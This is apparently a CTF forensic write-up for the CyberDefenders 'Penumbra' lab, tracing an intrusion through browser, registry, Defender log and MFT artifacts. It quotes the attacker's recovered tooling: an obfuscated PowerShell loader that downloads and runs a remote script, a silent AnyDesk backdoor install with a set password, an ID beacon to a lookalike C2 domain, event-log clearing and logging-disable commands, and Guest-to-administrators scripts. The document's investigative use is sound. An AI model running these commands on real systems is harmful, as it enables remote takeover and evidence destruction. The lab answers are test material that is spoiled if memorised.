# Penumbra Lab

![image.png](image.png)

# Context

Lab link: [https://cyberdefenders.org/blueteam-ctf-challenges/penumbra/](https://cyberdefenders.org/blueteam-ctf-challenges/penumbra/)

Suggested tools: DB Browser for SQLite, Registry Explorer/RECmd, FTK Imager, Autopsy, MFTECmd, Timeline Explorer, EvtxECmd, Text Editor, HexEditor

Tactics: Initial Access, Execution, Persistence, Privilege Escalation, Defense Evasion, Discovery, Collection, Command and Control, Exfiltration

# Scenario

**Wowza Technology** has suffered another breach, and this time security awareness training was not enough to stop it. The victim is **Patricia Kyrielight**, a document controller responsible for files tied to a classified government project still under development. Because her role gives her broad access to sensitive design and infrastructure documentation, compromising her workstation was enough to expose the inner workings of the project.

The incident came to light when an endpoint security alert flagged unauthorized remote-access software running on Patricia's machine, a direct violation of company policy. A closer look revealed far more than a policy breach: the attacker had already established persistence early in the day, then returned hours later for a hands-on session while Patricia was away from her desk. During that session they searched her files, pulled confidential material from her cloud-synced storage, and worked methodically to erase their tracks before disconnecting.

You have been handed a triage image of the affected workstation. Reconstruct the intrusion from initial access through exfiltration, account for the attacker's anti-forensic activity, and determine the full extent of what was accessed and taken.

# Initial Access

Q1- Tracing back to the source, according to the user's testimony, a weird pop-up kept appearing after she pasted a command from a suspicious site asking her to run something. It wouldn't stop until she clicked "Yes". Determine the URL responsible for hosting this command and the Microsoft product impersonated by that page.

Answer: `hxxp://telemetry.windows-diagnostics.net/`, Microsoft 365

Reason: Patricia's Brave browser history showed no live record of the initial-access lure page in the `urls` table, indicating the attacker deliberately purged that entry as part of anti-forensic cleanup; however, a query against `visited_links`, the table Chromium/Brave browsers maintain separately to support the CSS `:visited` link-color selector rather than user-facing history, returned two rows referencing `http://telemetry.windows-diagnostics.net/\` under both the `top_level_url` and `frame_url` columns, confirming the page was in fact visited despite its absence from the main history log. This domain masquerades as a legitimate Windows telemetry/diagnostics endpoint and hosted a ClickFix-style page (title "Let's protect your account") impersonating Microsoft 365, repeatedly triggering a native browser dialog instructing Patricia to paste and run a command until she clicked "Yes," delivering the initial payload onto the workstation. The exact visit timestamp could not be recovered, since `visited_links` retains no last-visit-time column and the corresponding `urls`/`visits` rows were deleted.

```sql
SELECT *
FROM visited_links
WHERE top_level_url LIKE '%telemetry%';

92	91	http://telemetry.windows-diagnostics.net/	http://telemetry.windows-diagnostics.net/	2
93	92	http://telemetry.windows-diagnostics.net/	http://telemetry.windows-diagnostics.net/	1
```

## CSS Visited Sites Forensic Remnants

**The Setup**

Chromium-based browsers (Chrome, Brave, Edge) store browsing history in more than one place. Most people — including attackers doing their own cleanup — only think of the `urls` and `visits` tables in `History` (the SQLite DB backing the visible History UI). But there's a second, separate table: `visited_links`, which exists purely to support the CSS `:visited` pseudo-selector — the mechanism that makes a link change color once you've clicked it.

**Why `visited_links` Exists at All**

Naively, you'd think `:visited` styling could just check the main history table. But that was actually a real, exploited privacy hole in the 2000s–2010s: a malicious page could set `a:visited { color: red }` for thousands of guessed URLs, then use JavaScript (`getComputedStyle`) to check which ones rendered red — silently reconstructing a visitor's browsing history via a CSS side-channel. Browsers fixed this by isolating visited-link data into its own partitioned, restricted-access structure, separate from the general-purpose history log, and locking down what JS can read back from `:visited` styles.

**The Forensic Payoff**

That partitioning is exactly why it survives cleanup. The table has (at least) two columns holding a URL — typically the top-level page URL and the frame URL — which is why a carved/raw view of it shows the **same URL doubled** in adjacent columns. That doubled-string pattern is a reliable fingerprint for identifying you're looking at `visited_links` rather than `urls`.

**101 example, concretely:**

```sql
SELECT * FROM visited_links WHERE top_level_url LIKE '%telemetry%';
```

returns rows like:

```
92  91  http://telemetry.windows-diagnostics.net/  http://telemetry.windows-diagnostics.net/  2
93  92  http://telemetry.windows-diagnostics.net/  http://telemetry.windows-diagnostics.net/  1
```

**Offsec / Anti-Forensic Angle**

Someone (attacker or cleanup script) who wipes browsing evidence almost always targets what's user-facing: the "Clear Browsing Data" UI, or a script/tool hardcoded to `DELETE FROM urls` / `DELETE FROM visits`. `visited_links` isn't exposed anywhere in browser chrome and isn't documented as part of "history" in most cleanup tutorials — so it's routinely missed. The result: the `urls` entry for a phishing page gets deleted, but `visited_links` still proves the page was rendered and visited, because the CSS engine needed that record to exist independently of the history log.

**Defsec / Investigative Angle**

- Don't stop at `History` (`urls`/`visits`) during triage — pull `visited_links` from the same SQLite file (or from Brave/Chrome/Edge equivalents) as a cross-check.
- The doubled-URL-column signature is your quick visual tell when working from a raw carve rather than a clean parsed DB.
- This is a good "trust but verify" artifact when a suspect claims they never visited a URL and the main history is suspiciously clean or was recently cleared — a `visited_links` hit contradicts a "never visited" claim even post-cleanup.
- Timestamps in this table are typically visit-count-oriented rather than precise per-visit timestamps (implementation-dependent), so pair it with other artifacts (DNS cache, proxy logs, EDR telemetry) for a full timeline rather than relying on it alone.

# Persistence

Q2- During evidence acquisition, a remote desktop application was discovered running on this employee's machine, which violated company policy. Determine when this application was installed on the system.

Answer: `2026-05-31 16:32`

Reason: Cross-referencing two independent artifacts confirms the unauthorized remote-access application, AnyDesk, was installed on Patricia's workstation at 2026-05-31 16:32:59 UTC. The `Amcache.hve` hive, parsed via `AmcacheParser.exe` against `c:\programdata\anydesk.exe`, recorded a `File Key Last Write Timestamp` of `2026-05-31 16:33:07`, corroborating first-execution/registration on disk, while the corresponding `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\AnyDesk` registry key's own `LastWrite` timestamp reads `2026-05-31 16:32:59`, seconds apart from the Amcache entry and consistent with a live software installation writing its uninstall metadata immediately after the executable drops to disk. This tight timestamp correlation across two independently-maintained artifacts (Amcache tracking execution/file presence, the registry tracking installer-driven key creation) rules out timestomping or manual tampering at this stage and anchors AnyDesk's installation as the persistence mechanism established early in the intrusion.

```powershell
PS C:\Users\Administrator\Desktop\Start Here\Tools\ZimmermanTools\net6> .\AmcacheParser.exe -f 'C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\Windows\AppCompat\Programs\Amcache.hve' --csv 'C:\Users\Administrator\Desktop\Start Here'

Line	Tag	Application Name	Program Id	File Key Last Write Timestamp	SHA1	Is Os Component	Full Path	File Extension	Link Date	Product Name	Size	Version	Product Version	Long Path Hash	Binary Type	Is Pe File	Bin File Version	Bin Product Version	Language	Description
3	Unchecked	Unassociated	000607e45347563c19a57cd63ab2e5d9b10c00000904	2026-05-31 16:33:07	6918c0be905c9fbb18d20fb78296251e270125c8	Unchecked	c:\programdata\anydesk.exe	.exe	2026-05-20 15:01:40	anydesk	8316856	9.7.4	9.7	anydesk.exe|3940f32896431094	pe32_i386	Unchecked	9.7.4.0	0.0.0.0	1033	
```

![image.png](image%201.png)

Q3- Windows Defender flagged the installation of this application. Identify the process ID of the installation process and the full command line used to execute it.

Answer: `6068`, `C:\Windows\system32\cmd.exe /c C:\ProgramData\AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --silent`

Reason: Windows Defender's `MPLog-20260411-015756.log` (located at `C:\ProgramData\Microsoft\Windows Defender\Support\) captured the installation command line via its behavior-monitoring engine, logging at **2026-05-31T16:32:46.608 UTC** that the command line \C:\Windows\System32\cmd.exe(C:\Windows\system32\cmd.exe /c C:\ProgramData\AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --silent)` was reported as low-fidelity ("lowfi"), meaning Defender's cloud-backed heuristics initially treated it as low-risk before a subsequent behavioral detection escalated it. Two seconds later, at 2026-05-31T16:32:48.153 UTC, Defender raised a full `DETECTIONEVENT` for `Behavior:Win32/SuspAnydesk.A` tied to `process:pid:6068`, confirming the installer executed as PID 6068, consistent with the earlier Amcache/registry timestamps (`2026-05-31 16:32:59`/`16:33:07`) placing all three artifacts within the same minute of activity. This installation was launched silently and configured for boot persistence (`--start-with-win --silent`), showing the attacker deliberately suppressed the normal AnyDesk installer UI to avoid alerting Patricia.

```powershell
# C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\ProgramData\Microsoft\Windows Defender\Support\MPLog-20260411-015756.log

2026-05-31T16:32:32.643 Bm signature throttled:0x000091b307051d85
Internal signature match:subtype=Lowfi, sigseq=0x000095D79EEEFAB6, sigsha=e2e0efce11c1cc2dd85bd2c3c242892a1a375324, cached=false, source=0, resourceid=0x246f22b9
2026-05-31T16:32:46.608 Engine:command line reported as lowfi: C:\Windows\System32\cmd.exe(C:\Windows\system32\cmd.exe /c C:\ProgramData\AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --silent)
2026-05-31T16:32:46.615 Using signature default action MP_THREAT_ACTION_ALLOW(6) for special threatID: 0x51f2c27e7ffffffe
...
2026-05-31T16:32:48.115 Threat Name: Behavior:Win32/SuspAnydesk.A, ThreadID: 80055d53, action 2 is replaced with 3.
2026-05-31T16:32:48.115 Threat Name: Behavior:Win32/SuspAnydesk.A, ThreadID: 80055d53, threat MP_THREAT_ACTION_QUARANTINE action is replaced to MP_THREAT_ACTION_REMOVE.
2026-05-31T16:32:48.153 DETECTIONEVENT MPSOURCE_UNKNOWN Behavior:Win32/SuspAnydesk.A behavior:process: C:\ProgramData\AnyDesk.exe, pid:6068:100825860944157;internalbehavior:549CBCFA4FA65481BCEB8E16A7B4D473;process:pid:6068,ProcessStart:134247187674246094;
2026-05-31T16:32:48.187 DETECTION_ADD#3 Behavior:Win32/SuspAnydesk.A behavior:process: C:\ProgramData\AnyDesk.exe, pid:6068:100825860944157 PropBag [length: 0, data: (null)]
2026-05-31T16:32:48.187 DETECTION_ADD#3 Behavior:Win32/SuspAnydesk.A internalbehavior:549CBCFA4FA65481BCEB8E16A7B4D473 PropBag [length: 0, data: (null)]
2026-05-31T16:32:48.187 DETECTION_ADD#3 Behavior:Win32/SuspAnydesk.A process:pid:6068,ProcessStart:134247187674246094 PropBag [length: 0, data: (null)]
```

# Privilege Escalation

Q4- Upon execution, several commands were run on the system including persistence attempts. Identify the RID of the account that was enabled, and provide the paths of the scripts assigned to it on logon and logoff.

Answer: `501`, `C:\Windows\Temp\`

Reason: Registry Explorer output from the mounted `SAM` hive shows the built-in Guest account, RID 501, with `Account Disabled` unchecked (i.e., enabled) and a `Last Login Time` of 2026-05-31 16:32:29 UTC, directly matching the AnyDesk installation window and confirming this account was activated as part of the same intrusion activity. Parsing the `SOFTWARE` hive at `Microsoft\Windows\CurrentVersion\Group Policy\Scripts\Logon\0\0` and the corresponding `Logoff\0\0` subkey reveals the attacker assigned this account a local Group Policy logon script at `C:\Windows\Temp\6F6E.bat` and a separate logoff script at `C:\Windows\Temp\6F6666.bat`, both staged in the world-writable `Temp` directory, a persistence technique that re-executes attacker-controlled code every time the Guest account logs on or off without requiring a scheduled task or service to survive scrutiny.

```powershell
# C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\Windows\System32\config\SAM: SAM\Domains\Account\Users
Valid User Id	User Id	Invalid Login Count	Total Login Count	Created On	Last Login Time	Last Password Change	Last Incorrect Password	Expires On	User Name	Full Name	Password Hint	Groups	Comment	User Comment	Home Directory	Internet User Name	Reset Data	Account Disabled	Home Directory Required	Password Not Required	Temp Duplicate Account	Normal User Account	Mns Logon Account	Interdomain Trust Account	Workstation Trust Account	Server Trust Account	Password Does Not Expire	Auto Locked
Checked	501	0	0	2026-04-10 19:03:25		2026-05-31 16:32:29			Guest			Guests	Built-in account for guest access to the computer/domain					Unchecked	Unchecked	Checked	Unchecked	Checked	Unchecked	Unchecked	Unchecked	Unchecked	Checked	Unchecked

# C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\Windows\System32\config\SOFTWARE: Microsoft\Windows\CurrentVersion\Group Policy\Scripts\Logon\0\0
Value Name	Value Type	Data	Value Slack	Is Deleted	Data Record Reallocated
Script	RegSz	C:\Windows\Temp\6F6E.bat	9B-D7	Unchecked	Unchecked

# C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\Windows\System32\config\SOFTWARE: Microsoft\Windows\CurrentVersion\Group Policy\Scripts\Logoff\0\0
Value Name	Value Type	Data	Value Slack	Is Deleted	Data Record Reallocated
Script	RegSz	C:\Windows\Temp\6F6666.bat	4D-00-10-ED-A4-60	Unchecked	Unchecked
```

![image.png](image%202.png)

Q5- Provide the full command found in the logon script discovered in the previous question.

Answer: `net localgroup administrators Guest /add`

Reason: Extracting resident `$DATA` attributes from `$MFT` via `MFTECmd.exe --dr` recovered the full content of both persistence scripts despite their deletion from disk. The logon script (`C:\Windows\Temp\6F6E.bat`, MFT record 334415) contains the single command `net localgroup administrators Guest /add`, which silently escalates the now-enabled Guest account (RID `501`) into the local Administrators group every time it logs on, while the corresponding logoff script (`C:\Windows\Temp\6F6666.bat`, MFT record 334416) runs `net localgroup administrators Guest /delete` to remove Guest from Administrators on logoff, a self-cleaning privilege-escalation toggle that grants admin rights only during an active Guest session and leaves no persistent elevated-group membership for a defender to catch during routine account audits.

```powershell
.\MFTECmd.exe -f 'C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\$MFT' --dr --csv 'C:\Users\Administrator\Desktop\Start Here'

PS C:\Users\Administrator\Desktop\Start Here\Resident> ls *6f6*bat*

    Directory: C:\Users\Administrator\Desktop\Start Here\Resident

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         8/3/2026   6:42 PM             42 334415-1_6F6E.bat.bin
-a----         8/3/2026   6:42 PM             45 334416-1_6F6666.bat.bin

PS C:\Users\Administrator\Desktop\Start Here> type .\334415-1_6F6E.bat.bin
net localgroup administrators Guest /add
PS C:\Users\Administrator\Desktop\Start Here> type .\334416-1_6F6666.bat.bin
net localgroup administrators Guest /delete
```

# Defense Evasion

Q6- Exclusion paths and processes were also added to Windows Defender. How many entries were added in total, and what are the processes added to the exclusion list?

Answer: 5, `powershell.exe`, `cmd.exe`

Reason: Parsing `Microsoft\Windows Defender\Exclusions\Paths` and `\Exclusions\Processes` from the `SOFTWARE` hive reveals 5 total exclusion entries added by the attacker: three path exclusions, `C:\Users\Public`, `C:\Temp`, and `C:\Windows\Temp`, matching the same staging directories used for the Guest-account persistence scripts identified earlier, plus two process exclusions, `powershell.exe` and `cmd.exe`, which prevent Defender's real-time and behavioral scanning from inspecting either interpreter regardless of what commands they execute. Combined, these exclusions form a self-consistent evasion setup: the attacker whitelisted the exact folders they were dropping payloads into and the exact shells they were using to run them, neutralizing Defender's visibility into the AnyDesk install, the Guest-account persistence `.bat` scripts, and any subsequent hands-on-keyboard activity from that point forward.

```powershell
# C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\Windows\System32\config\SOFTWARE: Microsoft\Windows Defender\Exclusions\Paths
Value Name	Value Type	Data	Value Slack	Is Deleted	Data Record Reallocated
C:\Users\Public	RegDword	0		Unchecked	Unchecked
C:\Temp	RegDword	0		Unchecked	Unchecked
C:\Windows\Temp	RegDword	0		Unchecked	Unchecked

# C:\Users\Administrator\Desktop\Start Here\Artifacts\disk image\C\Windows\System32\config\SOFTWARE: Microsoft\Windows Defender\Exclusions\Processes
Value Name	Value Type	Data	Value Slack	Is Deleted	Data Record Reallocated
powershell.exe	RegDword	0		Unchecked	Unchecked
cmd.exe	RegDword	0		Unchecked	Unchecked
```

Q7- After establishing persistence, several event logs were cleared. How many logs were cleared? Identify the first and last event log cleared during this process. (answer as filename)

Answer: 6, `Security.evtx`, `Microsoft-Windows-Windows Defender%4Operational.evtx`

Reason: Windows Defender's behavioral engine (`MPLog-20260411-015756.log`) captured a heavily obfuscated PowerShell download-cradle executed at 2026-05-31T16:31:51.615 UTC (`powershell.exe -nop -ep bypass -w hidden -NonInteractive -e <base64>`), which decoded to a self-respawning `try/catch` loop ultimately running `iex (iwr '<https://gist.githubusercontent.com/ChickenLoner/bf1fcc9872e7d3a7d7df22713e86daf5/raw/.../herewego>' -UseBasicParsing).Content`, a fileless in-memory execution of a remotely-hosted script. That script issued a series of `wevtutil cl` commands, successfully clearing 6 event logs: `Security`, `System`, `Application`, `Windows PowerShell`, `Microsoft-Windows-PowerShell/Operational`, and `Microsoft-Windows-Windows Defender/Operational`. `Security` logged its own `EventID 1102` at `16:33:26 UTC`, the earliest timestamp, making it the first log cleared, while `System`, `Windows PowerShell`, and `Microsoft-Windows-Windows Defender/Operational` were centrally logged as `EventID 104` entries inside `System.evtx` between `18:57:35` and `19:00:26 UTC`, the latter marking the last log cleared.

```powershell
Total logs cleared: 6
First cleared: Security.evtx (EventID 1102, 2026-05-31 16:33:26 UTC)
Last cleared: Microsoft-Windows-Windows Defender%4Operational.evtx (EventID 104, 2026-05-31 19:00:26 UTC)
Full list: Security, System, Application, Windows PowerShell,
  Microsoft-Windows-PowerShell/Operational, Microsoft-Windows-Windows Defender/Operational
Delivery mechanism: obfuscated PowerShell download cradle (MPLog, 2026-05-31T16:31:51.615 UTC)
  -> iex (iwr 'https://gist.githubusercontent.com/ChickenLoner/.../herewego').Content
  
# 1st powershell script
try {throw ""} catch {
  while (-not $?) {
    try { Start-Process powershell -ArgumentList "-nop -ep bypass -w hidden -e aQBlAHgAIAAoAGkAdwByACAAJwBoAHQAdABwAHMAOgAvAC8AZwBpAHMAdAAuAGcAaQB0AGgAdQBiAHUAcwBlAHIAYwBvAG4AdABlAG4AdAAuAGMAbwBtAC8AQwBoAGkAYwBrAGUAbgBMAG8AbgBlAHIALwBiAGYAMQBmAGMAYwA5ADgANwAyAGUANwBkADMAYQA3AGQANwBkAGYAMgAyADcAMQAzAGUAOAA2AGQAYQBmADUALwByAGEAdwAvAGYAMAAwAGMAMgBhADkAZQA2AGQAOAA0ADcAOQA1ADgAMgBjAGIANABkADMAYgAzADUAZAA0ADQANgA1ADAANQBmAGIANgA4ADYANABhADEALwBoAGUAcgBlAHcAZQBnAG8AJwAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcAKQAuAEMAbwBuAHQAZQBuAHQA" -Verb RunAs }
    catch { Write-Error "" -ErrorAction SilentlyContinue }
  }
}

# 2nd powershell script
iex (iwr 'https://gist.githubusercontent.com/ChickenLoner/bf1fcc9872e7d3a7d7df22713e86daf5/raw/f00c2a9e6d8479582cb4d3b35d446505fb6864a1/herewego' -UseBasicParsing).Content

# end of script content
wevtutil cl Security
wevtutil cl System
wevtutil cl Application
wevtutil cl "Windows PowerShell"
wevtutil cl "Microsoft-Windows-PowerShell/Operational"
wevtutil cl "Microsoft-Windows-PowerShell/Analytic"
wevtutil cl "Microsoft-Windows-Windows Defender/Operational"
Remove-Item "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -Force
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System" -Name "ScriptBlockLogging" -Value 0 -Force
Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -Value 0 -Force
```

![image.png](image%203.png)

![image.png](image%204.png)

# Command and Control

Q8- The threat actor took advantage of the user stepping away and gained access to the system via the installed remote desktop application. Identify when this access occurred.

Answer: `2026-05-31 18:28`

Reason: Recovering the resident `$DATA` attribute for `connection_trace.txt` from `$MFT` (MFT record `114018`, AnyDesk's own session log at `C:\ProgramData\AnyDesk\connection_trace.txt`) surfaced a single UTF-16LE encoded entry despite the live file being absent from the image, another instance of the attacker deleting an artifact while its content survived in an unallocated MFT record. The recovered line reads `Incoming 2026-05-31, 18:28 Passwd 1567778598 1567778598`, confirming the threat actor connected to Patricia's workstation via AnyDesk at `2026-05-31 18:28 UTC`, authenticating with a password rather than an accept-prompt, consistent with unattended access while she was away from her desk. This timestamp falls precisely between the Security log clear (16:33:26 UTC) and the System/PowerShell/Defender log clears (18:57-19:00 UTC), placing the hands-on-keyboard session as the activity that prompted the second, larger wave of log clearing carried out afterward to cover the session itself.

```powershell
PS C:\Users\Administrator\Desktop\Start Here\Resident> ls *connection_trace*
    Directory: C:\Users\Administrator\Desktop\Start Here\Resident
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         8/3/2026   8:02 PM            184 114018-9_connection_trace.txt.bin

PS C:\Users\Administrator\Desktop\Start Here\Resident> type 114018-9_connection_trace.txt.bin
I n c o m i n g         2 0 2 6 - 0 5 - 3 1 ,   1 8 : 2 8         P a s s w d                                                       1 5 6 7 7 7 8 5 9 8         1 5 6 7 7 7 8 5 9 8
```

Q9- The remote desktop application assigns unique IDs to both ends of a connection. Identify the ID assigned to the threat actor and the ID assigned to the user's machine.

Answer: `1567778598`, `1711782363`

Reason: Resident `$DATA` recovery of `id.txt` (MFT record `107515-3`, originally written to `C:\ProgramData\AnyDesk\id.txt`) recovered the value `1711782363`, the AnyDesk ID assigned to Patricia's own workstation. This file was generated by an attacker script that ran `(cmd.exe /c "C:\ProgramData\AnyDesk\anydesk.exe --get-id").Trim()`, wrote the result to `id.txt`, and then immediately exfiltrated it via `(New-Object System.Net.WebClient).DownloadString("<http://cdn.windows-update.net/?id=\$id>")\`, a GET request disguised as legitimate Windows Update traffic to a typosquat C2 domain, phoning the victim's own AnyDesk ID back to attacker infrastructure so the machine could be re-identified/reconnected to later. Combined with the threat actor's own ID, `1567778598`, recovered earlier from `connection_trace.txt`'s `Incoming` session record at `2026-05-31 18:28 UTC`, this fully identifies both endpoints of the remote-access session.

```powershell
# hxxps://gist.githubusercontent.com/ChickenLoner/bf1fcc9872e7d3a7d7df22713e86daf5/raw/f00c2a9e6d8479582cb4d3b35d446505fb6864a1/herewego

$clnt = New-Object System.Net.WebClient
$clnt.DownloadFile("http://download.anydesk.com/AnyDesk.exe", "C:\ProgramData\AnyDesk.exe")
cmd.exe /c C:\ProgramData\AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --silent
Start-Sleep -Seconds 10
echo Backdoor@99! | C:\ProgramData\AnyDesk\anydesk.exe --set-password
$id = (cmd.exe /c "C:\ProgramData\AnyDesk\anydesk.exe --get-id").Trim()
$id | Out-File "C:\ProgramData\AnyDesk\id.txt" -Force
(New-Object System.Net.WebClient).DownloadString("http://cdn.windows-update.net/?id=$id")

PS C:\Users\Administrator\Desktop\Start Here\Resident> ls *id.txt*

    Directory: C:\Users\Administrator\Desktop\Start Here\Resident

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         8/3/2026   8:02 PM             26 107515-3_id.txt.bin
-a----         8/3/2026   8:03 PM            226 343880-1_description-id.txt.bin
-a----         8/3/2026   8:03 PM            221 343926-1_description-sid.txt.bin
-a----         8/3/2026   8:03 PM            125 345516-1_description-id.txt.bin
-a----         8/3/2026   8:03 PM            126 345562-1_description-sid.txt.bin

PS C:\Users\Administrator\Desktop\Start Here\Resident> cp 107515-3_id.txt.bin ..
PS C:\Users\Administrator\Desktop\Start Here\Resident> type 107515-3_id.txt.bin
1711782363
```

# Discovery

Q10- After gaining access, the threat actor browsed both the file system and browser looking for interesting data, and came across a confidential folder synced from cloud storage. Identify the file the threat actor opened during this phase.

Answer: `LYNX_Budget_Allocation_FY2026_CONFIDENTIAL.xlsx`

Reason: Parsing Patricia's `Recent` shortcut folder (`C:\Users\patricia\AppData\Roaming\Microsoft\Windows\Recent\) with \LECmd` recovered a `.lnk` entry named `LYNX_Budget_Allocation_FY2026_CONFIDENTIAL`, targeting the file `LYNX_Budget_Allocation_FY2026_CONFIDENTIAL.xlsx`, with an embedded access timestamp of `2026-05-31 18:32:58 UTC`. This falls just four minutes after the AnyDesk connection at `18:28 UTC` and roughly fifteen minutes before the `office.7z` upload at `18:48 UTC`, placing it squarely within the threat actor's hands-on session rather than Patricia's own earlier browsing activity (which the browser history dashboard-HTML entries were separately confirmed to be). The filename itself, explicitly marked `CONFIDENTIAL` and referencing a project codenamed "LYNX," directly matches the case's description of classified government project documentation exposed through Patricia's Dropbox-synced `Work` folder, confirming this was the specific file the attacker located and opened during their file-system reconnaissance before staging and exfiltrating data.

![image.png](image%205.png)

# Collection

Q11- Proceeding with exfiltration, the threat actor used the user's browser to download a file compression utility. Browser history was cleared, but traces remain. Identify the full URL of the page used to obtain the files.

Answer: `https://www.7-zip.org/download.html`

Reason: Parsing Brave's session-restore data (`Session_13424719299168133`, SNSS format) from `C:\Users\patricia\AppData\Local\BraveSoftware\Brave-Browser\User Data\Default\Sessions\ with a dedicated SNSS parser recovered the full open-tab state at the time of capture, including a tab titled "Download" pointing to \<https://www.7-zip.org/download.html\`>, the official 7-Zip download page. This artifact survived independently of `History`, which had the corresponding entry deleted as part of the attacker's cleanup, since Chromium/Brave session-restore snapshots are written and rotated separately from the browsing history database. The adjacent `chrome://downloads/` tab in the same session snapshot corroborates that the download was actively checked immediately after being initiated, consistent with the $UsnJrnl evidence showing `7zr.exe` created in `C:\Users\patricia\Downloads\ at \2026-05-31 18:39:26 UTC`, just ahead of its four executions between `18:42`-`18:45 UTC` that produced `office.7z`.

## SNSS Session Parser

SNSS (Simple NSS, Chromium's internal "Sessions" format) is the proprietary binary structure Chromium-based browsers use to snapshot open tabs, navigation history per tab, and window state, written continuously to `Session_*`/`Tabs_*` files so a crashed or restarted browser can restore your session. It's undocumented and has no official parser, but since URLs/titles are stored as embedded plaintext strings, it's recoverable via raw string extraction or a purpose-built script, independent of (and often surviving after) the `History` database being cleared.

Below is a standalone Python script to extract URLs and Titles from a Brave SNSS session snapshot. 

```powershell
import struct
import sys

def align4(size):
    return (size + 3) & ~3

def read_uint32(data, pos):
    if pos + 4 > len(data):
        return None, pos
    val = struct.unpack_from('<I', data, pos)[0]
    return val, pos + 4

def read_string(data, pos):
    """Reads 4-byte length prefix + UTF-8 string + 4-byte alignment padding."""
    length, pos = read_uint32(data, pos)
    if length is None or length > 200000 or pos + length > len(data):
        return None, pos
    val = data[pos:pos+length].decode('utf-8', errors='replace')
    return val, pos + align4(length)

def read_string16(data, pos):
    """Reads 4-byte char length prefix + UTF-16LE string + 4-byte alignment padding."""
    char_count, pos = read_uint32(data, pos)
    if char_count is None or char_count > 100000:
        return None, pos
    byte_len = char_count * 2
    if pos + byte_len > len(data):
        return None, pos
    val = data[pos:pos+byte_len].decode('utf-16-le', errors='replace')
    return val, pos + align4(byte_len)

def parse_snss(filepath):
    with open(filepath, 'rb') as f:
        data = f.read()

    if len(data) < 8 or data[:4] != b'SNSS':
        print("[-] Invalid magic header. Not an SNSS file.")
        return

    version = struct.unpack_from('<I', data, 4)[0]
    print(f"[+] SNSS File Version: {version}")

    pos = 8
    tabs = {}

    while pos < len(data):
        if pos + 3 > len(data):
            break

        cmd_size, cmd_id = struct.unpack_from('<HB', data, pos)
        pos += 3
        payload_size = cmd_size - 1
        payload = data[pos:pos + payload_size]
        pos += payload_size

        # Command ID 6 = kCommandUpdateTabNavigation
        if cmd_id == 6 and len(payload) >= 12:
            try:
                # Payload offset 0: Payload internal length
                # Payload offset 4: Tab ID
                # Payload offset 8: Navigation Index
                tab_id = struct.unpack_from('<I', payload, 4)[0]
                
                # Navigation Pickle string parsing starts at offset 12
                p_pos = 12
                url, p_pos = read_string(payload, p_pos)
                title, p_pos = read_string16(payload, p_pos)

                if url and url.startswith(('http://', 'https://', 'brave://', 'chrome://')):
                    tabs[tab_id] = {'url': url, 'title': title or 'Untitled'}
            except Exception:
                continue

    print(f"\n[+] Extracted {len(tabs)} Tab Navigations:\n" + "="*50)
    for tid, info in tabs.items():
        print(f"Tab ID {tid:4d} | Title: {info['title']}\n            | URL  : {info['url']}\n")

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print("Usage: python parse_snss.py <path_to_Session_file>")
    else:
        parse_snss(sys.argv[1])
```

Q12- The threat actor used the file compression utility to compress files from the cloud storage folder. Most of these files were not synced locally prior to the intrusion. How many files were force-synced to local during this process?

Answer: 35

Reason: Filtering `$MFT` for every `.docx`/`.xlsx` file under `Dropbox` with a `Last Record Change0x10` timestamp inside the threat actor's active window (`2026-05-31 18:28`-`18:48 UTC`) and excluding alternate-data-stream rows returned 38 candidate files spanning `Work\Projects\LYNX_GovProject`, `Work\Projects\Client_Roadmaps`, `Work\Internal`, `Work\HR_Admin`, `Work\Desktop`, and `Invoices`. Cross-referencing the `Created0x30` (`$FILE_NAME`), `SI<FN`, and `Copied` fields isolated exactly 3 files, `Dept_Budget_Summary_FY2026.xlsx`, `Salary_Schedule_FY2026_STRICTLY_CONFIDENTIAL.xlsx`, and `Document_Tracking_Log_Q1_2026.xlsx` (`Work\Desktop`), that carried a populated `Created0x30` timestamp of `2026-05-31 16:09:45 UTC`, meaning their `$FILE_NAME` attribute was independently updated during Patricia's own normal work session hours before the intrusion began, and a `Copied` flag of `Unchecked`, indicating these three were already locally materialized prior to the attack. The remaining 35 files all shared a blank `Created0x30`, `SI<FN = Unchecked`, and `Copied = Checked`, MFTECmd's heuristic signature for a genuine file-materialization event, confirming these were the files force-synced from Dropbox's cloud-only placeholder state to local disk specifically during the threat actor's `7zr.exe` compression run, distinct from the three pre-existing files that merely happened to fall within the same time window through routine background sync activity.

```powershell
Force-synced files: 35
Total candidate .docx/.xlsx files touched in window: 38
Excluded (pre-existing, already local before intrusion):
  Dept_Budget_Summary_FY2026.xlsx (Created0x30: 2026-05-31 16:09:45, Copied: Unchecked)
  Salary_Schedule_FY2026_STRICTLY_CONFIDENTIAL.xlsx (Created0x30: 2026-05-31 16:09:45, Copied: Unchecked)
  Document_Tracking_Log_Q1_2026.xlsx - Work\Desktop (Created0x30: 2026-05-31 16:09:45, Copied: Unchecked)
Discriminator: Created0x30 populated + SI<FN=Checked + Copied=Unchecked = pre-existing local file
               Created0x30 blank + SI<FN=Unchecked + Copied=Checked = genuinely force-synced during attack window
Source: $MFT (MFTECmd), filtered Dropbox\* .docx/.xlsx, 2026-05-31 18:28-18:48 UTC
```

![image.png](image%206.png)

Q13- What is the name of the output compressed file?

Answer: `office.7z`

